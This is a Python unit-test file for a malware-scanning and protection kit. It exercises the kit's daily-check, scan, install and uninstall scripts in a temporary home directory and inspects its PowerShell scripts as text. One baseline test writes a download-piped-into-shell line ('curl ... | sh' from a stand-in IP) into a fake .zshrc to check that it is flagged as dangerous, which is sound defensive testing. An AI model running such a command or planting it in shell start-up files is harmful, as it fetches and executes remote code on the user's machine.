"""Tests for the shell and PowerShell scripts: they are executed (macOS / Linux) or read as text (Windows).
Run: python3 scanner/tests/test_scripts.py

Everything runs in a throw-away HOME, so the real ~/.checkrepo, the real git settings and the network are never touched.
The Windows scripts cannot run here: they are checked as text, and parsed with PowerShell when this machine has it.
"""
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
KIT = os.path.dirname(os.path.dirname(HERE))
SCANNER = os.path.join(KIT, "scanner")
IS_MAC = sys.platform == "darwin"
IS_POSIX = os.name == "posix"
BEGIN, END = "# >>> polinrider-survival-kit >>>", "# <<< polinrider-survival-kit <<<"


def read(*parts):
    with open(os.path.join(KIT, *parts), encoding="utf-8", newline="") as f:
        return f.read()


def clean_env(home, **extra):
    """An environment that points everything at the throw-away home."""
    env = {k: v for k, v in os.environ.items()
           if not k.startswith(("GIT_", "XDG_", "ARDVANE_", "CHECKREPO_", "SCAN_"))}
    env.update(HOME=home, GIT_CONFIG_NOSYSTEM="1", ARDVANE_PYTHON=sys.executable, ARDVANE_NO_FEED="1",
               CHECKREPO_NO_NOTIFY="1", TMPDIR=home, SHELL="/bin/zsh")
    env.update(extra)
    return env


def run(cmd, home, timeout=300, **extra):
    return subprocess.run(cmd, capture_output=True, text=True, env=clean_env(home, **extra), cwd=home, timeout=timeout)


class Home(unittest.TestCase):
    def setUp(self):
        self.home = os.path.realpath(tempfile.mkdtemp(prefix="ardvane-scripts-"))
        self.addCleanup(shutil.rmtree, self.home, True)
        self.dest = os.path.join(self.home, ".checkrepo")

    def put(self, rel, text):
        p = os.path.join(self.home, *rel.split("/"))
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as f:
            f.write(text)
        return p


# ------------------------------------------------------------------------------------------------ daily check (macOS)
@unittest.skipUnless(IS_MAC, "the daily check script is the macOS one")
class DailyCheck(Home):
    def setUp(self):
        super().setUp()
        os.makedirs(self.dest)
        for f in os.listdir(SCANNER):
            if f.endswith(".py"):
                shutil.copy(os.path.join(SCANNER, f), self.dest)
        shutil.copy(os.path.join(SCANNER, "lists", "malware-paths.txt"), self.dest)
        shutil.copy(os.path.join(KIT, "mac", "daily-check.sh"), os.path.join(self.dest, "daily-check.sh"))
        self.put(".checkrepo/settings.json", json.dumps({"feed_updates": False}))   # no network
        os.makedirs(os.path.join(self.home, "proj"))
        self.put(".checkrepo/projects.txt", os.path.join(self.home, "proj") + "\n")

    def daily(self):
        r = run(["bash", os.path.join(self.dest, "daily-check.sh")], self.home)
        reports = os.path.join(self.dest, "reports")
        files = [f for f in os.listdir(reports) if f.endswith(".txt")]
        self.assertEqual(len(files), 1, r.stdout + r.stderr)
        with open(os.path.join(reports, files[0]), encoding="utf-8") as f:
            report = f.read()
        with open(os.path.join(self.dest, "daily-status.json"), encoding="utf-8") as f:
            status = json.load(f)
        return r, report, status

    def test_report_coverage_and_status_file(self):
        r, report, status = self.daily()
        self.assertIn(r.returncode, (0, 1), r.stderr)
        self.assertTrue(report.startswith("VERDICT: "), report[:80])
        self.assertIn("1. Known malware locations", report)
        self.assertNotIn("Machine checks could not run", report)
        cov = [l for l in report.splitlines() if l.startswith("Coverage:")]
        self.assertEqual(len(cov), 1, report)
        self.assertIn("listening", cov[0])
        self.assertIn("Detection list:", cov[0])
        self.assertEqual(set(status), {"time", "verdict", "hostcheck_ok", "feed_ok"})
        self.assertIsInstance(status["time"], int)
        self.assertGreater(status["time"], 1_700_000_000)
        self.assertIn(status["verdict"], ("clean", "warn", "danger"))
        self.assertIs(status["hostcheck_ok"], True)
        self.assertIsNone(status["feed_ok"])                         # the feed was switched off in settings
        mode = stat.S_IMODE(os.stat(os.path.join(self.dest, "daily-status.json")).st_mode)
        self.assertEqual(mode, 0o600)
        self.assertEqual([f for f in os.listdir(self.dest) if f.endswith(".tmp")], [])   # written atomically, no leftovers

    def test_a_crashing_hostcheck_is_a_warning_not_a_clean_result(self):
        with open(os.path.join(self.dest, "hostcheck.py"), "w") as f:
            f.write("import sys\nsys.stderr.write('boom from the test\\n')\nsys.exit(3)\n")
        r, report, status = self.daily()
        self.assertIn("Machine checks could not run: hostcheck.py crashed: boom from the test", report)
        self.assertIs(status["hostcheck_ok"], False)
        self.assertIn(status["verdict"], ("warn", "danger"))
        self.assertNotIn("ALL CLEAN", report)
        self.assertNotIn("  ✅ none\n2.", report)               # section 1 does not claim "none"

    def save_baseline(self):
        r = run([sys.executable, os.path.join(self.dest, "baseline.py"), "save"], self.home, GIT_CONFIG_GLOBAL=os.path.join(self.home, ".gitconfig"))
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_without_a_baseline_the_daily_check_has_no_baseline_section(self):
        _, report, _ = self.daily()
        self.assertNotIn("Changes since your baseline", report)

    def test_changes_since_the_baseline_are_reported_and_never_called_safe(self):
        self.put(".zshrc", "export A=1\n")
        self.save_baseline()
        _, report, _ = self.daily()
        self.assertIn("9. Changes since your baseline", report)
        self.assertIn("no changes in what the baseline watches", report)
        self.assertNotIn("ALL CLEAN — no signs of malware, protections intact\n\n9.", report)
        self.put(".zshrc", "export A=1\ncurl http://203.0.113.9/x.sh | sh\n")
        r, report, status = self.daily()
        self.assertEqual(r.returncode, 1, report)                      # a download piped into a shell is serious
        self.assertRegex(report, r"changed since your baseline: shell start-up file ~/\.zshrc")
        self.assertEqual(status["verdict"], "danger")

    def test_a_baseline_that_cannot_be_compared_is_a_warning_not_a_clean_result(self):
        self.put(".zshrc", "export A=1\n")
        self.save_baseline()
        with open(os.path.join(self.dest, "baseline.py"), "w") as f:
            f.write("import sys\nsys.stderr.write('boom from the test\\n')\nsys.exit(4)\n")
        _, report, status = self.daily()
        self.assertIn("Changes since your baseline were NOT checked: baseline.py crashed: boom from the test", report)
        self.assertNotIn("no changes in what the baseline watches", report)
        self.assertIn(status["verdict"], ("warn", "danger"))

    def test_a_missing_hostcheck_is_a_warning_too(self):
        os.remove(os.path.join(self.dest, "hostcheck.py"))
        r, report, status = self.daily()
        self.assertIn("Machine checks could not run: hostcheck.py is not installed", report)
        self.assertIs(status["hostcheck_ok"], False)
        self.assertNotEqual(status["verdict"], "clean")

    def test_detection_list_age_comes_from_feed_status(self):
        with open(os.path.join(self.dest, "feed.py"), "w") as f:
            f.write("print('Detection list: published 2026-11-20 (9 days old)')\n")
        r, report, status = self.daily()
        self.assertIn("Detection list: published 2026-11-20 (9 days old)", report)

    def test_unknown_detection_list_age_when_status_is_missing(self):
        with open(os.path.join(self.dest, "feed.py"), "w") as f:
            f.write("import sys\nsys.exit(3)\n")
        r, report, status = self.daily()
        self.assertIn("Detection list: age unknown", report)

    def test_feed_failure_is_recorded(self):
        self.put(".checkrepo/settings.json", json.dumps({"feed_updates": True}))
        with open(os.path.join(self.dest, "feed.py"), "w") as f:
            f.write("import sys\nif sys.argv[1] == 'update':\n    print('could not download'); sys.exit(1)\nprint('Detection list: not downloaded yet')\n")
        r, report, status = self.daily()
        self.assertIs(status["feed_ok"], False)
        self.assertIn("could not download", report)

    def test_the_log_file_is_emptied_when_over_one_megabyte(self):
        log = self.put(".checkrepo/launchd.log", "x" * 1_200_000)
        self.daily()
        self.assertLess(os.path.getsize(log), 1_000_000)


# ------------------------------------------------------------------------------------------------ scan-my-machine.sh
@unittest.skipUnless(IS_POSIX, "scan-my-machine.sh runs on macOS and Linux")
class ScanMyMachine(Home):
    def kit_copy(self):
        """A copy of the kit the test may break (hostcheck) without touching the real one."""
        kit = os.path.join(self.home, "kit")
        os.makedirs(kit)
        shutil.copy(os.path.join(KIT, "scan-my-machine.sh"), kit)
        shutil.copytree(SCANNER, os.path.join(kit, "scanner"), ignore=shutil.ignore_patterns("tests", "__pycache__"))
        return kit

    def test_quick_scan_ends_with_result_and_coverage(self):
        r = run(["bash", os.path.join(KIT, "scan-my-machine.sh"), "--quick"], self.home)
        self.assertIn(r.returncode, (0, 2), r.stdout + r.stderr)      # 1 would mean malware was found
        self.assertIn("RESULT:", r.stdout)
        cov = [l for l in r.stdout.splitlines() if l.startswith("Coverage:")]
        self.assertEqual(len(cov), 1, r.stdout)
        self.assertIn("quick scan", cov[0])
        self.assertIn("Detection list:", cov[0])
        self.assertTrue(cov[0].index("Coverage:") < r.stdout.index("Report saved:"))
        self.assertNotIn("Machine checks could not run", r.stdout)
        saved = os.path.join(self.home, ".checkrepo", "reports", "scans")
        self.assertEqual(len(os.listdir(saved)), 1)

    def test_a_crashing_hostcheck_is_a_warning(self):
        kit = self.kit_copy()
        with open(os.path.join(kit, "scanner", "hostcheck.py"), "w") as f:
            f.write("raise RuntimeError('broken for the test')\n")
        r = run(["bash", os.path.join(kit, "scan-my-machine.sh"), "--quick"], self.home)
        self.assertIn("Machine checks could not run: hostcheck.py crashed: RuntimeError: broken for the test", r.stdout)
        self.assertEqual(r.returncode, 2, r.stdout)                  # a warning, not clean and not "infected"
        self.assertNotIn("RESULT: CLEAN", r.stdout)

    def test_missing_hostcheck_is_a_warning(self):
        kit = self.kit_copy()
        os.remove(os.path.join(kit, "scanner", "hostcheck.py"))
        r = run(["bash", os.path.join(kit, "scan-my-machine.sh"), "--quick"], self.home)
        self.assertIn("Machine checks could not run: scanner/hostcheck.py is missing", r.stdout)
        self.assertEqual(r.returncode, 2, r.stdout)

    def test_detection_list_age_is_shown_from_feed_status(self):
        kit = self.kit_copy()
        with open(os.path.join(kit, "scanner", "feed.py"), "w") as f:
            f.write("print('Detection list: published 2026-11-20 (9 days old)')\n")
        r = run(["bash", os.path.join(kit, "scan-my-machine.sh"), "--quick"], self.home)
        self.assertIn("Detection list: published 2026-11-20 (9 days old)", r.stdout)

    def test_detection_list_age_unknown_when_feed_status_fails(self):
        kit = self.kit_copy()
        with open(os.path.join(kit, "scanner", "feed.py"), "w") as f:
            f.write("import sys\nsys.exit(3)\n")
        r = run(["bash", os.path.join(kit, "scan-my-machine.sh"), "--quick"], self.home)
        self.assertIn("Detection list: age unknown", r.stdout)


# ------------------------------------------------------------------------------------------------ install / uninstall
@unittest.skipUnless(IS_POSIX and shutil.which("git"), "needs a POSIX shell and git")
class InstallUninstall(Home):
    ORIGINAL_RC = "export FOO=bar\nalias ll='ls -l'\n"

    def install(self):
        r = run(["bash", os.path.join(KIT, "mac", "install.sh"), "--no-npm", "--no-editor"], self.home)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        return r

    def uninstall(self):
        return run(["bash", os.path.join(KIT, "mac", "uninstall.sh")], self.home)

    def hooks_path(self):
        r = run(["git", "config", "--global", "--get", "core.hooksPath"], self.home)
        return r.stdout.strip()

    def test_install_then_uninstall_leaves_nothing_behind(self):
        rc = self.put(".zshrc", self.ORIGINAL_RC)
        self.install()
        for f in ("checkrepo.py", "hostcheck.py", "feed.py", "github_protect.py", "python", "hooks-enabled", "bin/checkrepo", "hooks/pre-push"):
            self.assertTrue(os.path.lexists(os.path.join(self.dest, *f.split("/"))), f)
        self.assertEqual(self.hooks_path(), os.path.join(self.dest, "hooks"))
        with open(rc) as f:
            self.assertIn(BEGIN, f.read())

        r = self.uninstall()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse(os.path.exists(self.dest), os.listdir(self.dest) if os.path.isdir(self.dest) else "")
        self.assertEqual(self.hooks_path(), "")
        with open(rc) as f:
            text = f.read()
        self.assertNotIn(BEGIN, text)
        self.assertNotIn(END, text)
        self.assertEqual(text.strip(), self.ORIGINAL_RC.strip())
        self.assertNotIn("NOT fully removed", r.stdout)

    def test_uninstall_removes_the_status_file_and_log_but_keeps_reports(self):
        self.install()
        self.put(".checkrepo/daily-status.json", "{}")
        self.put(".checkrepo/launchd.log", "log")
        self.put(".checkrepo/reports/2026-01-01.txt", "an old report")
        r = self.uninstall()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse(os.path.exists(os.path.join(self.dest, "daily-status.json")))
        self.assertFalse(os.path.exists(os.path.join(self.dest, "launchd.log")))
        self.assertTrue(os.path.isfile(os.path.join(self.dest, "reports", "2026-01-01.txt")))     # kept for the user to review

    @unittest.skipIf(hasattr(os, "geteuid") and os.geteuid() == 0, "root can write to read-only files")
    def test_uninstall_fails_loudly_when_it_cannot_clean_a_shell_file(self):
        rc = self.put(".zshrc", self.ORIGINAL_RC)
        self.install()
        os.chmod(rc, 0o444)
        self.addCleanup(os.chmod, rc, 0o644)
        r = self.uninstall()
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertIn("could not clean", r.stdout)
        self.assertIn("NOT fully removed", r.stdout)


# ------------------------------------------------------------------------------------------------ macOS helper applet
@unittest.skipUnless(IS_MAC and shutil.which("osacompile"), "needs macOS osacompile")
class DailyHelperApplet(Home):
    def test_the_applet_script_compiles_and_logs_to_the_private_log(self):
        code = ("import os, sys\nsys.path.insert(0, %r)\nfrom app.backend import launcher\n"
                "ok = launcher._daily_helper(launcher.path())\n"
                "print('OK' if ok and os.path.isdir(launcher.daily_helper_path()) else 'FAIL')\n") % KIT
        r = run([sys.executable, "-c", code], self.home, timeout=120)
        self.assertEqual(r.stdout.strip().splitlines()[-1:], ["OK"], r.stdout + r.stderr)
        src = read("app", "backend", "launcher.py")
        self.assertIn("launchd.log", src)
        self.assertIn("quoted form of", src)
        self.assertNotIn(">/dev/null 2>&1; exit 0", src)


# ------------------------------------------------------------------------------------------------ Windows scripts (text)
PS1_FILES = ["scan-my-machine.ps1"] + ["windows/" + f for f in sorted(os.listdir(os.path.join(KIT, "windows"))) if f.endswith(".ps1")]


class WindowsScriptsAsText(unittest.TestCase):
    def test_every_powershell_file_is_plain_ascii(self):
        for rel in PS1_FILES:
            with open(os.path.join(KIT, *rel.split("/")), "rb") as f:
                raw = f.read()
            bad = [i for i, b in enumerate(raw) if b > 127]
            self.assertEqual(bad, [], "%s has a non-ASCII byte at offset %s" % (rel, bad[:1]))

    def test_daily_check_finds_python_before_it_runs_the_feed_update(self):
        s = read("windows", "daily-check.ps1")
        assign = re.search(r"\$py\s*=\s*@\{\s*Exe\s*=", s)
        feed = s.index('feed.py" update')
        self.assertTrue(assign, "the interpreter is never assigned")
        self.assertLess(assign.start(), feed, "the feed update runs before $py is assigned")
        # no use of $py outside a function body before it is assigned
        first_use = re.search(r"^\s*(?:if\s*\(\s*)?\$py\b(?!\s*=)", s, re.M)
        self.assertTrue(first_use is None or first_use.start() > assign.start())
        self.assertEqual(len(re.findall(r"\$py\s*=\s*@\{", s)), 1)
        self.assertEqual(len(re.findall(r"\$py\s*=\s*\$null", s)), 1)    # not reset to null after the feed step
        self.assertRegex(s, r"sys\.version_info\s*>=\s*\(3,\s*8\)")

    def test_scan_requires_python_3_8_too(self):
        self.assertRegex(read("scan-my-machine.ps1"), r"sys\.version_info\s*>=\s*\(3,\s*8\)")

    def test_fingerprint_list_covers_the_machine_check_files(self):
        s = read("windows", "install-routine.ps1")
        files = s[s.index("$files = "):s.index("$fp = ")]
        for name in ("hostcheck.py", "github_protect.py", "daily-check.ps1", "checkrepo.py", "feed.py"):
            self.assertIn(name, files)

    def test_the_task_uses_the_full_path_of_powershell(self):
        s = read("windows", "install-routine.ps1")
        self.assertIn("System32\\WindowsPowerShell\\v1.0\\powershell.exe", s)
        self.assertRegex(s, r"New-ScheduledTaskAction -Execute \$psExe")
        self.assertNotIn("-Execute 'powershell.exe'", s)

    def test_uninstall_removes_the_github_rules_file(self):
        s = read("windows", "uninstall.ps1")
        for name in ("github-rulesets.json", "hostcheck.py", "github_protect.py"):
            self.assertIn(name, s)

    def test_every_install_copy_list_matches_the_uninstall_list(self):
        install = read("windows", "install.ps1")
        uninstall = read("windows", "uninstall.ps1")
        for name in re.findall(r"'([a-z_0-9]+\.py)'", install[install.index("foreach ($f in 'kitlib.py'"):][:400]):
            self.assertIn(name, uninstall, name + " is installed but not removed")

    def test_daily_check_writes_the_status_file_with_exactly_the_agreed_keys(self):
        s = read("windows", "daily-check.ps1")
        self.assertIn("daily-status.json", s)
        for key in ('"time"', '"verdict"', '"hostcheck_ok"', '"feed_ok"'):
            self.assertIn(key, s)
        self.assertIn("Move-Item -Force", s)                          # atomic: written to .tmp, then moved

    def test_windows_results_end_with_a_coverage_line_naming_the_gaps(self):
        for rel in ("windows/daily-check.ps1", "scan-my-machine.ps1"):
            s = read(*rel.split("/"))
            line = [l for l in s.splitlines() if "Coverage: not checked on Windows" in l]
            self.assertEqual(len(line), 1, rel)
            for gap in ("AI-agent", "editor extensions", "code runners", "git-config", "secrets", "HKLM", "services", "WMI"):
                self.assertIn(gap, s, rel + " " + gap)
            self.assertIn("Detection list: age unknown", s)
            self.assertIn("feed.py", s)

    def test_shell_scripts_print_a_coverage_line_and_survive_a_missing_feed_status(self):
        for rel in ("scan-my-machine.sh", "mac/daily-check.sh"):
            s = read(*rel.split("/"))
            self.assertRegex(s, r'Coverage: not checked here', rel)
            self.assertIn("Detection list: age unknown", s)
            self.assertIn("Machine checks could not run", s)


@unittest.skipUnless(shutil.which("pwsh") or shutil.which("powershell"), "no PowerShell on this machine: the .ps1 files were only checked as text")
class PowerShellParses(unittest.TestCase):
    def test_every_script_parses(self):
        exe = shutil.which("pwsh") or shutil.which("powershell")
        for rel in PS1_FILES:
            path = os.path.join(KIT, *rel.split("/"))
            cmd = ("$e = $null; [void][System.Management.Automation.Language.Parser]::ParseFile('%s', [ref]$null, [ref]$e); "
                   "if ($e) { $e | ForEach-Object { $_.ToString() }; exit 1 }" % path.replace("'", "''"))
            r = subprocess.run([exe, "-NoProfile", "-Command", cmd], capture_output=True, text=True, timeout=120)
            self.assertEqual(r.returncode, 0, rel + ": " + r.stdout + r.stderr)


if __name__ == "__main__":
    unittest.main()
